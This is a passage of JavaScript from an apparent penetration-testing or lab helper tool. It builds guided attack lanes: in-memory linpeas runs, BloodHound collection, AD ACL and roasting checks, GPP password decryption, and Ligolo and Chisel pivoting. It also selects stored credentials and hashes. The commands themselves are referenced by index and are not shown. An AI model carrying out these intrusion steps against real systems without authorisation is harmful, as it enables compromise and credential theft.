                  { title: 'Sweep SUID Binaries, Capabilities & Cron Jobs', sub: 'Checks the top 3 Linux privilege escalation vectors in one command.', cmdIndex: 2 }
                ]
              },
              {
                id: 'lin-enum-linpeas',
                label: 'Stream & Run linpeas.sh',
                portLabel: 'Automated Sweep',
                steps: [
                  { title: 'Stream linpeas.sh from Kali HTTP Server into sh', sub: 'Executes linPEAS directly in memory without touching disk.', cmdIndex: 0 }
                ]
              },
              {
                id: 'lin-enum-remote',
                label: 'Remote Sweep from Kali (SSH)',
                portLabel: 'Port 22',
                lockedWhen: function () { return !sshOpen; },
                lockBadge: 'Port 22 Closed',
                steps: [
                  { title: 'Run Enumeration One-Liner Remotely over SSH', sub: 'Checks id, kernel, sudo, SUID, and capabilities non-interactively.', cmdIndex: 3 }
                ]
              }
            ]
          }
        ];
      } else if (id === 'bloodhound-collect') {
        rawGroups = [
          {
            id: 'all',
            icon: 'zap',
            label: 'BloodHound Collection Lanes',
            lanes: [
              {
                id: 'bh-python',
                label: 'bloodhound-python (Recommended)',
                portLabel: 'Remote from Kali',
                steps: [
                  { title: 'Collect AD Graph Remotely with bloodhound-python', sub: 'Queries LDAP/SMB and writes *_bloodhound.zip on Kali.', cmdIndex: 0 },
                  { title: 'Launch BloodHound GUI & Import ZIP', sub: 'Or drag-and-drop the ZIP directly into Obol.', cmdIndex: 2 }
                ]
              },
              {
                id: 'bh-nxc',
                label: 'NetExec --bloodhound',
                portLabel: 'Remote from Kali',
                steps: [
                  { title: 'Collect AD Graph via NetExec LDAP', sub: 'Alternative remote collector built into NetExec.', cmdIndex: 1 },
                  { title: 'Launch BloodHound GUI', sub: 'Import the generated ZIP archive.', cmdIndex: 2 }
                ]
              },
              {
                id: 'bh-sharphound',
                label: 'On-Host SharpHound.exe',
                portLabel: 'From Windows Foothold',
                steps: [
                  { title: 'Run SharpHound Collector on Target', sub: 'Collects domain data from inside a Windows foothold.', cmdIndex: 3 },
                  { title: 'Import bhloot ZIP on Kali', sub: 'Load the exfiltrated archive into BloodHound or Obol.', cmdIndex: 4 }
                ]
              }
            ]
          }
        ];
      } else if (id === 'ad-path-manual') {
        rawGroups = [
          {
            id: 'all',
            icon: 'zap',
            label: 'Manual AD Enumeration Lanes',
            lanes: [
              {
                id: 'ad-man-acl',
                label: 'Remote ACL & Writable Object Sweep',
                portLabel: 'bloodyAD + nxc',
                steps: [
                  { title: 'Find All Objects Writable by Current User (bloodyAD)', sub: 'Single highest-signal check for GenericAll / WriteDacl / AddMember edges.', cmdIndex: 1 },
                  { title: 'Check Domain Admins DACL & Group Members', sub: 'Inspects who holds rights over Domain Admins.', cmdIndex: 0 },
                  { title: 'List Domain Admins Members', sub: 'Enumerates current members of Domain Admins.', cmdIndex: 2 }
                ]
              },
              {
                id: 'ad-man-roast-adcs',
                label: 'Remote Roast, Delegation & ADCS Sweep',
                portLabel: 'NetExec LDAP',
                steps: [
                  { title: 'Enumerate Privileged Accounts (--admin-count)', sub: 'Lists high-value accounts with adminCount=1.', cmdIndex: 3 },
                  { title: 'Check Delegation & ADCS Templates (-M adcs -M maq)', sub: 'Checks constrained/unconstrained delegation, ADCS templates, and MachineAccountQuota.', cmdIndex: 6 },
                  { title: 'Hunt Account Descriptions for Passwords (-M user-desc)', sub: 'Checks user description attributes for leaked credentials.', cmdIndex: 7 }
                ]
              },
              {
                id: 'ad-man-onhost',
                label: 'On-Host Built-In & PowerView Sweep',
                portLabel: 'In-Session',
                steps: [
                  { title: 'Built-In Groups, Privileges & Domain Admins', sub: 'Zero-upload check using native whoami and net commands.', cmdIndex: 15 },
                  { title: 'PowerView Nested Groups & Outbound ACLs', sub: 'Finds nested group memberships and interesting ACL edges from a Windows shell.', cmdIndex: 12 }
                ]
              }
            ]
          }
        ];
      } else if (id === 'smb-share-inventory' || id === 'gpp-passwords') {
        var isGppMove = id === 'gpp-passwords';
        launcherSub = 'Recursively list custom readable shares (e.g. Replication) and bulk-pull GPP XML files with smbclient before falling back to SYSVOL-only modules.';
        rawGroups = [
          {
            id: 'all',
            icon: 'folder',
            label: 'SMB Share & GPP Discovery Lanes',
            lanes: [
              {
                id: 'null-guest-share-gpp',
                label: 'Null / Guest Recursive Share & GPP XML Decrypt',
                portLabel: 'Port 445 · Null/Guest',
                lockedWhen: function () { return !smbOpen; },
                lockBadge: 'Port 445 Closed',
                steps: isGppMove ? [
                  { title: 'Recursively Dump Readable Share (smbclient -N)', sub: 'Downloads all readable files from custom shares like Replication without credentials.', cmdIndex: 0 },
                  { title: 'Search Downloaded XMLs for cpassword (grep)', sub: 'Locates Groups.xml, Services.xml, and ScheduledTasks.xml containing cpassword.', cmdIndex: 1 },
                  { title: 'Decrypt GPP cpassword Value (gpp-decrypt)', sub: 'Decrypts the AES-256 cpassword attribute into plaintext.', cmdIndex: 2 }
                ] : [
                  { title: 'Recursively List Custom Readable Share (smbclient -N)', sub: 'Walks custom shares like Replication without credentials (nxc -M gpp_password only checks SYSVOL by default).', cmdIndex: 0 },
                  { title: 'Bulk-Download GPP XML Files (Groups.xml / Services.xml)', sub: 'Pulls Groups.xml, Services.xml, and ScheduledTasks.xml from any nested folder.', cmdIndex: 1 },
                  { title: 'Decrypt GPP cpassword Value (gpp-decrypt)', sub: 'Decrypts the AES-256 cpassword attribute into plaintext.', cmdIndex: 7 }
                ]
              },
              {
                id: 'auth-share-spider',
                label: 'Authenticated Share Spider & Recursive Listing',
                portLabel: 'Port 445 · Auth',
                lockedWhen: function () { return !smbOpen; },
                lockBadge: 'Port 445 Closed',
                steps: isGppMove ? [
                  { title: 'Recursively Dump Share with Credentials (smbclient)', sub: 'Downloads all accessible files from the target share.', cmdIndex: 3 },
                  { title: 'Search Downloaded XMLs for cpassword (grep)', sub: 'Locates cpassword attributes across downloaded GPP XML files.', cmdIndex: 1 },
                  { title: 'Decrypt Discovered GPP cpassword', sub: 'Decrypts any discovered cpassword string.', cmdIndex: 2 }
                ] : [
                  { title: 'Recursively List Share with Credentials (smbclient)', sub: 'Lists all nested directories and files on the target share.', cmdIndex: 2 },
                  { title: 'Spider All Readable Shares via NetExec (spider_plus)', sub: 'Catalogs readable files across every non-default SMB share.', cmdIndex: 3 },
                  { title: 'Decrypt Discovered GPP cpassword', sub: 'Decrypts any discovered cpassword string.', cmdIndex: 7 }
                ]
              }
            ]
          }
        ];
      }
    } else if (category === 'pivoting') {
      launcherSub = 'Follow the ordered tunnel setup steps between Kali and your foothold host.';
      if (id === 'ligolo-tunnel-pivot' || id === 'pivot-ligolo') {
        var cmdLen = (action.commands || []).length;
        var hasRouteStep = cmdLen >= 3;
        var step2CmdIdx = (cmdLen >= 4 && hasLinShell && !hasWinShell) ? 2 : 1;
        var step3CmdIdx = cmdLen >= 4 ? 3 : 2;
        rawGroups = [
          {
            id: 'all',
            icon: 'zap',
            label: 'Ligolo-ng Tunnel Sequence',
            lanes: [
              {
                id: 'ligolo-chain',
                label: 'Ligolo-ng TUN Interface + Route',
                portLabel: 'TCP 11601',
                steps: [
                  { title: 'Step 1 (On Kali Terminal 1) · Create TUN & Start Proxy', sub: 'Creates the ligolo TUN interface and starts ligolo-proxy listening on 11601.', cmdIndex: 0 },
                  { title: 'Step 2 (On Target Shell) · Stage & Connect Agent', sub: 'Stages the OS-matched ligolo agent binary on the foothold and connects back to Kali.', cmdIndex: step2CmdIdx }
                ].concat(hasRouteStep ? [
                  { title: 'Step 3 (On Kali Terminal 2 & Ligolo Console) · Add Route & Start Tunnel', sub: 'In ligolo-proxy run session -> 1 -> start, then add the internal subnet route on Kali.', cmdIndex: step3CmdIdx }
                ] : [])
              }
            ]
          }
        ];
      } else if (id === 'pivot-chisel-socks') {
        rawGroups = [
          {
            id: 'all',
            icon: 'zap',
            label: 'Chisel SOCKS5 Proxy Sequence',
            lanes: [
              {
                id: 'chisel-chain',
                label: 'Chisel Reverse SOCKS5 Tunnel',
                portLabel: 'TCP 8080 -> 1080',
                steps: [
                  { title: 'Step 1 (On Kali) · Start Chisel Reverse Server', sub: 'Listens on port 8080 for incoming reverse tunnel connections.', cmdIndex: 0 },
                  { title: 'Step 2 (On Foothold) · Connect Chisel Client (R:socks)', sub: 'Opens SOCKS5 proxy on Kali 127.0.0.1:1080 for proxychains.', cmdIndex: 1 }
                ]
              }
            ]
          }
        ];
      } else if (id === 'pivot-ssh-portforward') {
        rawGroups = [
          {
            id: 'all',
            icon: 'zap',
            label: 'SSH Port Forwarding Mode',
            lanes: [
              {
                id: 'ssh-local-fwd',
                label: 'Local Port Forward (-L)',
                portLabel: 'Reach Internal Service',
                steps: [
                  { title: 'Forward Local Kali Port Through SSH Foothold', sub: 'Binds a local port on Kali and forwards traffic to the internal host:port.', cmdIndex: 0 }
                ]
              },
              {
                id: 'ssh-remote-fwd',
                label: 'Remote Port Forward (-R)',
                portLabel: 'Expose Kali Listener',
                steps: [
                  { title: 'Expose Kali Listener Port on the Foothold Host', sub: 'Allows an isolated internal host to connect back to your Kali listener via the foothold.', cmdIndex: 1 }
                ]
              }
            ]
          }
        ];
      }
    }

    if (!rawGroups.length) return null;

    // Evaluate steps and lanes
    var groups = rawGroups.map(function (g) {
      var evaluatedLanes = (g.lanes || []).map(function (l) {
        var steps = (l.steps || []).map(function (s, idx) {
          var cIdx = typeof s.cmdIndex === 'number' ? s.cmdIndex : 0;
          var cmdObj = (action.commands || [])[cIdx] || {};
          var fillObj = filled[cIdx] || {};
          var filledStr = fillObj.filled || cmdObj.run || '';
          var un = (root.OBOL && root.OBOL.command && typeof root.OBOL.command.unfilledTokens === 'function')
            ? root.OBOL.command.unfilledTokens(filledStr) : [];
          var earnedMap = (root.OBOL && root.OBOL.command && root.OBOL.command.EARNED_TOKENS) || {};
          var gated = !!(fillObj.blocked || un.some(function (t) { return !!earnedMap[t]; }));
          var alreadyOpen = typeof s.alreadyOpenWhen === 'function' ? !!s.alreadyOpenWhen() : false;
          var ranExact = (root.OBOL && root.OBOL.command && typeof root.OBOL.command.commandRanExactOrSig === 'function')
            ? root.OBOL.command.commandRanExactOrSig(filledStr, activities, params, target) : false;
          var triedEpoch = (root.OBOL && root.OBOL.command && typeof root.OBOL.command.commandTriedInEpoch === 'function')
            ? root.OBOL.command.commandTriedInEpoch(action, cmdObj, filledStr, activities, epoch, target) : false;
          var settled = (!s.ignoreSettled && cmdObj) ? commandSettled(cmdObj, facts) : false;
          var customDone = typeof s.doneWhen === 'function' ? !!s.doneWhen() : false;
          var directDone = customDone || settled || ranExact || triedEpoch;
          return {
            stepNum: idx + 1,
            title: s.title || ('Step ' + (idx + 1)),
            sub: s.sub || cmdObj.note || '',
            cmdIndex: cIdx,
            filled: filledStr,
            tool: cmdObj.tool || action.tool || '',
            locus: commandLocus(cmdObj),
            directDone: directDone,
            done: directDone || alreadyOpen,
            implicitDone: false,
            alreadyOpen: alreadyOpen,
            alreadyOpenBadge: s.alreadyOpenBadge || 'Ready',
            gated: gated,
            unfilled: un
          };
        });

        // Implicit Prerequisite Completion (A3b):
        // If a later step in the same lane has completed (directDone), mark earlier setup/connect steps in this lane as done!
        var highestDirectDone = -1;
        for (var si = steps.length - 1; si >= 0; si--) {
          if (steps[si].directDone) { highestDirectDone = si; break; }
        }
        for (var pi = 0; pi < highestDirectDone; pi++) {
          if (!steps[pi].done) {
            steps[pi].done = true;
            steps[pi].implicitDone = true;
          }
        }
        steps.forEach(function (st) {
          st.needsPrevStepPaste = !st.done && !!st.gated;
          if (st.alreadyOpen && !st.directDone && !st.implicitDone) {
            st.statusBadge = st.alreadyOpenBadge;
          } else if (st.done) {
            st.statusBadge = 'Completed';
          } else if (st.gated) {
            st.statusBadge = 'Paste Prev Step First';
          } else {
            st.statusBadge = 'Step ' + st.stepNum + ' · Ready';
          }
        });

        var laneDone = (typeof l.doneWhen === 'function' && l.doneWhen())
          || (steps.length > 0 && steps[steps.length - 1].done && !steps[steps.length - 1].alreadyOpen);
        var laneLocked = !laneDone && typeof l.lockedWhen === 'function' && !!l.lockedWhen();
        var status = laneDone ? 'done' : (laneLocked ? 'locked' : 'ready');
        var badge = laneDone ? 'Completed' : (laneLocked ? (l.lockBadge || l.lockReason || 'Locked') : (l.readyBadge || 'Ready'));
        var badgeIcon = laneDone ? 'check' : (laneLocked ? 'lock' : 'check');

        return {
          id: l.id,
          label: l.label,
          portLabel: l.portLabel || '',
          status: status,
          badge: badge,
          badgeIcon: badgeIcon,
          lockReason: laneLocked ? (l.lockReason || '') : '',
          steps: steps
        };
      });
      return {
        id: g.id,
        icon: g.icon || 'zap',
        label: g.label,
        lanes: evaluatedLanes
      };
    });

    // Resolve active group & lane selection from eng.ui.pathChooserSel[action.id] or smart default
    var savedSel = (eng.ui && eng.ui.pathChooserSel && eng.ui.pathChooserSel[id]) || {};
    var selectedGroup = groups.filter(function (g) { return g.id === savedSel.groupId; })[0];
    if (!selectedGroup) {
      if (id === 'flag-hunt-windows') {
        var onHostGrp = groups.filter(function (g) { return g.id === 'onhost'; })[0];
        var anyOnHostReady = onHostGrp && onHostGrp.lanes.some(function (l) { return l.status === 'ready'; });
        selectedGroup = anyOnHostReady ? onHostGrp : groups[0];
      } else {
        selectedGroup = groups[0];
      }
    }
    var selectedLane = (selectedGroup.lanes || []).filter(function (l) { return l.id === savedSel.laneId; })[0];
    if (!selectedLane) {
      selectedLane = (selectedGroup.lanes || []).filter(function (l) { return l.status === 'ready'; })[0]
        || (selectedGroup.lanes || []).filter(function (l) { return l.status === 'done'; })[0]
        || (selectedGroup.lanes || [])[0];
    }

    return {
      actionId: id,
      category: category,
      launcherTitle: launcherTitle,
      launcherSub: launcherSub,
      needsBothFlagsOnHost: (id === 'flag-hunt-root-windows' || id === 'flag-hunt-root-linux') ? !!needsBothFlagsOnHost : false,
      callout: callout,
      groups: groups,
      selectedGroupId: selectedGroup ? selectedGroup.id : '',
      selectedLaneId: selectedLane ? selectedLane.id : '',
      selectedGroup: selectedGroup || null,
      selectedLane: selectedLane || null
    };
  }

  function pcMakeLane(def, deckVariantSel) {
    deckVariantSel = deckVariantSel || {};
    var laneId = def.id;
    var steps = (def.steps || []).map(function (st, idx) {
      var stepId = st.id || ('step-' + (idx + 1));
      var variants = Array.isArray(st.variants) ? st.variants.map(function (v) {
        return {
          id: v.id,
          label: v.label || v.id,
          tool: v.tool || st.tool || '',
          locus: v.locus || st.locus || 'remote',
          command: v.command || '',
          note: v.note || st.note || '',
          isEducatedGuess: v.isEducatedGuess,
          verifiedPath: v.verifiedPath,
          guessBadge: v.guessBadge
        };
      }) : undefined;
      var savedVarId = deckVariantSel[laneId + ':' + stepId];
      var chosenVar = null;
      if (variants && variants.length) {
        if (savedVarId) {
          chosenVar = variants.filter(function (v) { return v.id === savedVarId; })[0];
        }
        if (!chosenVar && st.selectedVariantId) {
          chosenVar = variants.filter(function (v) { return v.id === st.selectedVariantId; })[0];
        }
        if (!chosenVar) chosenVar = variants[0];
      }
      var resolvedCmd = chosenVar ? chosenVar.command : (st.command || '');
      var resolvedTool = chosenVar ? (chosenVar.tool || st.tool || '') : (st.tool || '');
      var resolvedLocus = chosenVar ? (chosenVar.locus || st.locus || 'remote') : (st.locus || 'remote');
      var resolvedNote = (chosenVar && chosenVar.note) ? chosenVar.note : (st.note || '');
      var resolvedIsGuess = (chosenVar && typeof chosenVar.isEducatedGuess === 'boolean')
        ? chosenVar.isEducatedGuess
        : !!st.isEducatedGuess;
      var resolvedVerified = (chosenVar && typeof chosenVar.verifiedPath === 'boolean')
        ? chosenVar.verifiedPath
        : !!st.verifiedPath;
      var resolvedGuessBadge = (chosenVar && chosenVar.guessBadge) || st.guessBadge || 'Educated Guess';
      return {
        stepNum: idx + 1,
        id: stepId,
        label: st.label || st.title || ('Step ' + (idx + 1)),
        title: st.label || st.title || ('Step ' + (idx + 1)),
        tool: resolvedTool,
        locus: resolvedLocus,
        command: resolvedCmd,
        filled: resolvedCmd,
        note: resolvedNote,
        sub: resolvedNote,
        done: !!st.done,
        needsPrevStepPaste: !!st.needsPrevStepPaste && !st.done,
        isEducatedGuess: resolvedIsGuess && !st.done,
        verifiedPath: resolvedVerified && !st.done,
        guessBadge: resolvedGuessBadge,
        variantLabel: st.variantLabel || 'Tool:',
        variants: variants,
        selectedVariantId: chosenVar ? chosenVar.id : (st.selectedVariantId || ''),
        paramGroups: Array.isArray(st.paramGroups) ? st.paramGroups : [],
        fillInputs: Array.isArray(st.fillInputs) ? st.fillInputs : []
      };
    });

    var highestDone = -1;
    for (var si = steps.length - 1; si >= 0; si--) {
      if (steps[si].done) { highestDone = si; break; }
    }
    for (var pi = 0; pi < highestDone; pi++) {
      steps[pi].done = true;
      steps[pi].needsPrevStepPaste = false;
      steps[pi].isEducatedGuess = false;
    }

    var isLocked = !!def.locked;
    var allDone = !isLocked && (!!def.done || (steps.length > 0 && steps.every(function (s) { return !!s.done; })));
    var status = isLocked ? 'locked' : 'ready';
    var lockReason = isLocked ? (def.lockReason || 'Locked') : '';
    function shortLockBadge(r) {
      if (!r) return 'Locked';
      if (/scan|nmap/i.test(r)) return 'Needs Scan';
      if (/5985.*3389|ports.*closed/i.test(r)) return 'Ports Closed';
      if (/5985/i.test(r)) return 'Port 5985 Off';
      if (/3389/i.test(r)) return 'Port 3389 Off';
      if (/445/i.test(r)) return 'Port 445 Off';
      if (/\b22\b/i.test(r)) return 'Port 22 Off';
      if (/domain controller|\bad\b|88|389|ldap|kerberos/i.test(r)) return 'Needs AD / DC';
      if (/admin|root|privilege|dacl|writable/i.test(r)) return 'Needs Admin';
      if (/share/i.test(r)) return 'Needs Share';
      if (/cred|auth/i.test(r)) return 'Needs Creds';
      if (/shell|on-host/i.test(r)) return 'Needs Shell';
      if (r.length <= 13) return r;
      return r.split(/\s*[(:·-]\s*/)[0].slice(0, 13);
    }
    var badge = isLocked ? (def.lockBadge || shortLockBadge(lockReason)) : (allDone ? 'Done' : 'Ready');
    var badgeIcon = isLocked ? 'lock' : 'check';

    return {
      id: laneId,
      actionId: def.actionId || '',
      title: def.title,
      label: def.title,
      sub: def.sub || '',
      portLabel: def.portLabel || def.sub || '',
      status: status,
      done: allDone,
      badge: badge,
      badgeIcon: badgeIcon,
      lockReason: lockReason,
      steps: steps
    };
  }

  function buildDeck(facts, params, eng, opts) {
    eng = eng || ((root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function') ? root.OBOL.store.active() : null) || {};
    params = params || eng.params || {};
    facts = facts || ((root.OBOL && root.OBOL.store && typeof root.OBOL.store.factSet === 'function') ? root.OBOL.store.factSet() : null);
    opts = opts || {};

    var buildDeckTgt = String((params && params.target) || (eng && eng.activeTarget) || '').trim();
    if (facts && !facts._resolvedContext && buildDeckTgt && root.OBOL && root.OBOL.context && typeof root.OBOL.context.resolve === 'function') {
      try {
        var resolvedDeckCtx = root.OBOL.context.resolve({
          engagement: eng,
          target: buildDeckTgt,
          facts: facts,
          params: params,
          locus: 'overview'
        });
        if (resolvedDeckCtx) {
          facts = resolvedDeckCtx.facts || facts;
          params = resolvedDeckCtx.params || params;
        }
      } catch (eDeckCtx) {}
    }

    var ctx = (root.OBOL && root.OBOL.command && typeof root.OBOL.command.buildContext === 'function')
      ? root.OBOL.command.buildContext(facts, { params: params, profile: eng.profile })
      : (params || {});

    var allFacts = (root.OBOL && root.OBOL.store && typeof root.OBOL.store.factSet === 'function')
      ? root.OBOL.store.factSet()
      : facts;
    function hasFact(k) { return !!(facts && typeof facts.has === 'function' && facts.has(k)); }
    function factVals(k) { return (facts && typeof facts.values === 'function') ? (facts.values(k) || []) : []; }
    function hasAnyFact(k) { return hasFact(k) || !!(allFacts && typeof allFacts.has === 'function' && allFacts.has(k)); }
    function allFactVals(k) {
      var local = factVals(k);
      var global = (allFacts && allFacts !== facts && typeof allFacts.values === 'function') ? (allFacts.values(k) || []) : [];
      return local.concat(global);
    }

    var openPorts = (root.OBOL && root.OBOL.command && typeof root.OBOL.command.openPorts === 'function' && facts)
      ? root.OBOL.command.openPorts(facts) : [];
    var hasPortScan = openPorts.length > 0;
    function isPortOpen(p) {
      if (hasFact('port:' + p)) return true;
      if (openPorts.indexOf(p) >= 0) return true;
      return false;
    }

    var target = params.target || ctx.target || '{{target}}';
    var domain = params.domain || (ctx.domain && ctx.domain.indexOf('<') < 0 ? ctx.domain : '') || '';
    var authRealm = params.authRealm || params.auth_realm || (ctx.authRealm && ctx.authRealm.indexOf('<') < 0 ? ctx.authRealm : '') || (ctx.auth_realm && ctx.auth_realm.indexOf('<') < 0 ? ctx.auth_realm : '') || '';
    var explicitUser = params.user || params.username || '';
    var user = explicitUser || (ctx.user && ctx.user.indexOf('<') < 0 ? ctx.user : '') || (ctx.username && ctx.username.indexOf('<') < 0 ? ctx.username : '') || '';
    var password = params.password || '';
    var nthash = params.nthash || '';
    var dahash = params.dahash || (ctx.dahash && ctx.dahash.indexOf('<') < 0 ? ctx.dahash : '') || '';
    var lhost = params.lhost || ctx.lhost || '{{lhost}}';
    var lport = params.lport || ctx.lport || '4444';

    var credsAvail = factVals('credential.available');
    var credsPlain = factVals('credential.plaintext');
    var credsPass = credsPlain.concat(factVals('credential.password')).concat(credsAvail.filter(function (c) { return c && (c.password || c.secret); }));
    var credsHash = factVals('credential.ntlm_hash').concat(factVals('hash.ntlm')).concat(factVals('credential.nthash')).concat(credsAvail.filter(function (c) { return c && (c.nthash || c.hash || c.ntlm); }));
    if (!user) {
      var firstCred = credsPass[0] || credsHash[0] || credsAvail[0];
      if (firstCred && (firstCred.username || firstCred.user)) user = firstCred.username || firstCred.user;
      if (!domain && firstCred && firstCred.domain) domain = firstCred.domain;
    }
    if (!password && credsPass.length) {
      var matchPass = user
        ? credsPass.filter(function (c) { return String(c.username || c.user || '').toLowerCase() === String(user).toLowerCase(); })[0]
        : credsPass[0];
      if (matchPass && (matchPass.password || matchPass.secret)) password = matchPass.password || matchPass.secret;
    }
    if (!nthash && credsHash.length) {
      var matchHash = user
        ? credsHash.filter(function (c) { return String(c.username || c.user || '').toLowerCase() === String(user).toLowerCase(); })[0]
        : credsHash[0];
      if (matchHash && (matchHash.nthash || matchHash.hash || matchHash.ntlm)) nthash = matchHash.nthash || matchHash.hash || matchHash.ntlm;
    }
    if (!password && !nthash && !explicitUser) {
      if (ctx.password && ctx.password.indexOf('<') < 0) password = ctx.password;
      if (ctx.nthash && ctx.nthash.indexOf('<') < 0) nthash = ctx.nthash;
    }
    if (nthash && nthash.indexOf(':') >= 0) nthash = nthash.split(':').pop();
    if (dahash && dahash.indexOf(':') >= 0) dahash = dahash.split(':').pop();

    var hasCred = !!(user && (password || nthash || dahash))
      || hasFact('credential.available') || hasFact('credential.plaintext') || hasFact('credential.password') || hasFact('credential.ntlm_hash') || hasFact('hash.ntlm') || hasFact('credential.nthash') || hasFact('credential.validated');
    var anyAdminFact = hasFact('access.admin') || hasFact('access.system') || hasFact('access.root') || hasFact('access.admin_shell') || !!dahash;
    var hasSystemOrRootShell = !!(hasFact('access.system') || hasFact('access.root') || hasFact('access.admin_shell'));
    var adminFactUsers = factVals('access.admin').concat(factVals('access.system')).map(function (v) {
      var raw = v && (v.username || v.user || v.identity) ? String(v.username || v.user || v.identity).trim() : '';
      return raw.replace(/^.*[\\\/]/, '').replace(/@.*$/, '').toLowerCase();
    }).filter(Boolean);
    var userLower = String(user || '').replace(/^.*[\\\/]/, '').replace(/@.*$/, '').toLowerCase();
    var hasExplicitNonAdminCred = !!(explicitUser && hasCred && adminFactUsers.length > 0 && adminFactUsers.indexOf(userLower) < 0 && !/^(administrator|admin|root|system|obol)$/i.test(userLower));
    var isSelectedUserAdmin = user
      ? ((hasCred && /^(administrator|admin|root|system|obol)$/i.test(userLower)) || adminFactUsers.indexOf(userLower) >= 0 || ((adminFactUsers.length === 0 || (hasSystemOrRootShell && !hasExplicitNonAdminCred) || !hasCred) && anyAdminFact))
      : anyAdminFact;
    var isAdmin = isSelectedUserAdmin;
    var uacFilteredAdmin = isUacFilteredAdmin(facts);
    var hasUnfilteredAdmin = isAdmin && !uacFilteredAdmin;
    var hasRoot = hasFact('access.root') || isAdmin;
    var activeUser = (isAdmin && dahash && !user) ? 'Administrator' : (user || '{{user}}');
    var activeHash = (isAdmin && dahash && !nthash) ? dahash : nthash;
    var useHashAuth = !!(activeHash && !password);
    var secretKind = password ? 'password' : (activeHash ? 'nthash' : (hasCred ? 'credential' : 'none'));
    var hasSecretForAuth = !!(password || activeHash);
    var effAuthDomain = authRealm || domain || '';
    var resolvedCred = facts && facts._resolvedContext && facts._resolvedContext.credential;
    var isLocalAuthRealm = !!(
      (resolvedCred && resolvedCred.accountType === 'local')
      || (authRealm && (
        authRealm === '.'
        || (domain && authRealm.toLowerCase() !== domain.toLowerCase() && authRealm.toLowerCase() !== domain.toLowerCase().split('.')[0] && authRealm.indexOf('.') < 0)
      ))
    );
    var domPrefix = effAuthDomain ? (effAuthDomain + '/') : '';
    var activeIdentity = {
      username: user || (isAdmin && dahash ? 'Administrator' : ''),
      domain: effAuthDomain || '',
      secretKind: secretKind,
      isAdmin: isAdmin,
      label: (user || (isAdmin && dahash ? 'Administrator' : ''))
        ? ((effAuthDomain ? (effAuthDomain + '\\') : '') + (user || 'Administrator') + ' (' + (isAdmin ? 'Admin · ' : '') + secretKind + ')')
        : 'Unauthenticated / Null Session'
    };

    var hasSmb = isPortOpen(445) || isPortOpen(139) || hasFact('service.smb') || hasFact('smb.reachable') || hasFact('smb.authenticated') || hasFact('smb.shares') || hasFact('smb.readable_share');
    var hasWinrm = hasFact('port:5985') || hasFact('port:5986') || openPorts.indexOf(5985) >= 0 || openPorts.indexOf(5986) >= 0 || hasFact('service.winrm') || hasFact('winrm.reachable') || hasFact('host.winrm_enabled') || hasFact('winrm.authenticated');
    var hasRdp = hasFact('port:3389') || openPorts.indexOf(3389) >= 0 || hasFact('service.rdp') || hasFact('rdp.reachable') || hasFact('host.rdp_enabled') || hasFact('rdp.authenticated');
    var hasSsh = isPortOpen(22) || hasFact('service.ssh') || hasFact('ssh.reachable') || hasFact('ssh.authenticated');
    var hasFreeswitchEsl = isPortOpen(8021) || hasFact('service.freeswitch') || hasFact('vuln.freeswitch') || hasFact('freeswitch.authenticated');
    var hasLdap = isPortOpen(389) || isPortOpen(636) || isPortOpen(3268) || isPortOpen(3269) || hasFact('ldap.reachable') || hasFact('service.ldap') || hasFact('ad.anonymous_bind') || hasFact('ldap.authenticated');
    var isDc = hasLdap || isPortOpen(88) || hasFact('kerberos.reachable') || hasFact('ad.dc_candidate') || hasFact('service.kerberos') || hasFact('ad.dc');

    var hasTgsHash = hasAnyFact('hash.tgs') || hasAnyFact('kerberos.tgs_hash');
    var hasAsrepHash = hasAnyFact('hash.asrep') || hasAnyFact('kerberos.asrep_hash');
    var hasUserList = hasAnyFact('ad.user_list') || hasAnyFact('ad.users') || hasAnyFact('smb.users');
    var hasAclLead = hasFact('ad.acl_abuse') || hasFact('ad.acl_lead') || hasFact('ad.control_paths') || hasFact('ad.attack_paths') || hasFact('ad.acl_writable');
    var hasForceChangePw = hasFact('ad.ForceChangePassword') || factVals('ad.acl_abuse').some(function (v) { return v && /ForceChangePassword|AllExtendedRights|GenericAll|GenericWrite/i.test(String(v.right || v.rights || '')); });
    var hasBhCollected = hasAnyFact('ad.graph.collected') || hasAnyFact('ad.bloodhound_collected') || hasAnyFact('ad.control_paths') || hasAnyFact('ad.attack_paths');
    var hasDcsyncRights = hasFact('ad.domain_control') || hasFact('ad.dcsync_rights');
    var hasGppXml = hasAnyFact('loot.gpp') || hasAnyFact('ad.gpp_xml') || hasAnyFact('smb.gpp_xml_found') || allFactVals('config.review').some(function (v) { return v && v.kind === 'gpp_xml'; });
    var gppCpassCand = allFactVals('credential.candidate').filter(function (v) { return v && (v.kind === 'gpp_cpassword' || v.kind === 'gpp_plaintext'); });
    var hasGppCpass = hasAnyFact('ad.gpp_cpassword') || hasAnyFact('vuln.gpp_cpassword') || gppCpassCand.length > 0;
    var gppCpassVal = (gppCpassCand.filter(function (v) { return v.cpassword || v.secret || v.value; })[0] || {}).cpassword
      || (gppCpassCand[0] && (gppCpassCand[0].secret || gppCpassCand[0].value))
      || ctx.cpassword
      || '{{cpassword}}';
    var tgsUsers = allFactVals('hash.tgs').map(function (v) { return v && (v.username || v.user) ? String(v.username || v.user).toLowerCase() : ''; }).filter(Boolean);
    var asrepUsers = allFactVals('hash.asrep').map(function (v) { return v && (v.username || v.user) ? String(v.username || v.user).toLowerCase() : ''; }).filter(Boolean);
    var allPlainCreds = allFactVals('credential.plaintext').concat(allFactVals('credential.password'));
    var crackedPlainUsers = allPlainCreds.map(function (v) { return v && (v.username || v.user) ? String(v.username || v.user).toLowerCase() : ''; }).filter(Boolean);
    var tgsCracked = hasTgsHash && (hasAnyFact('credential.cracked') || tgsUsers.some(function (u) { return crackedPlainUsers.indexOf(u) >= 0; }));
    var asrepCracked = hasAsrepHash && (hasAnyFact('credential.cracked') || asrepUsers.some(function (u) { return crackedPlainUsers.indexOf(u) >= 0; }));

    var isLinux = hasFact('os.linux') || hasFact('foothold.linux') || (hasSsh && !hasSmb && !hasWinrm && !hasRdp && hasPortScan);
    var isWindows = hasFact('os.windows') || hasFact('foothold.windows') || hasSmb || hasWinrm || hasRdp || !isLinux;
    var isLinuxOnly = isLinux && !hasFact('os.windows') && !hasFact('foothold.windows') && !hasWinrm && !hasLdap;

    var hasWinShell = hasFact('foothold.windows') || hasFact('access.desktop') || hasFact('access.admin_shell') || (!isLinuxOnly && (hasFact('access.system') || hasFact('access.admin'))) || (hasFact('access.shell') && !isLinuxOnly);
    var hasInteractiveAdminShell = hasFact('access.admin_shell') || hasFact('access.system')
      || (hasFact('access.desktop') && factVals('access.desktop').some(function (v) { return v && v.admin === true; }))
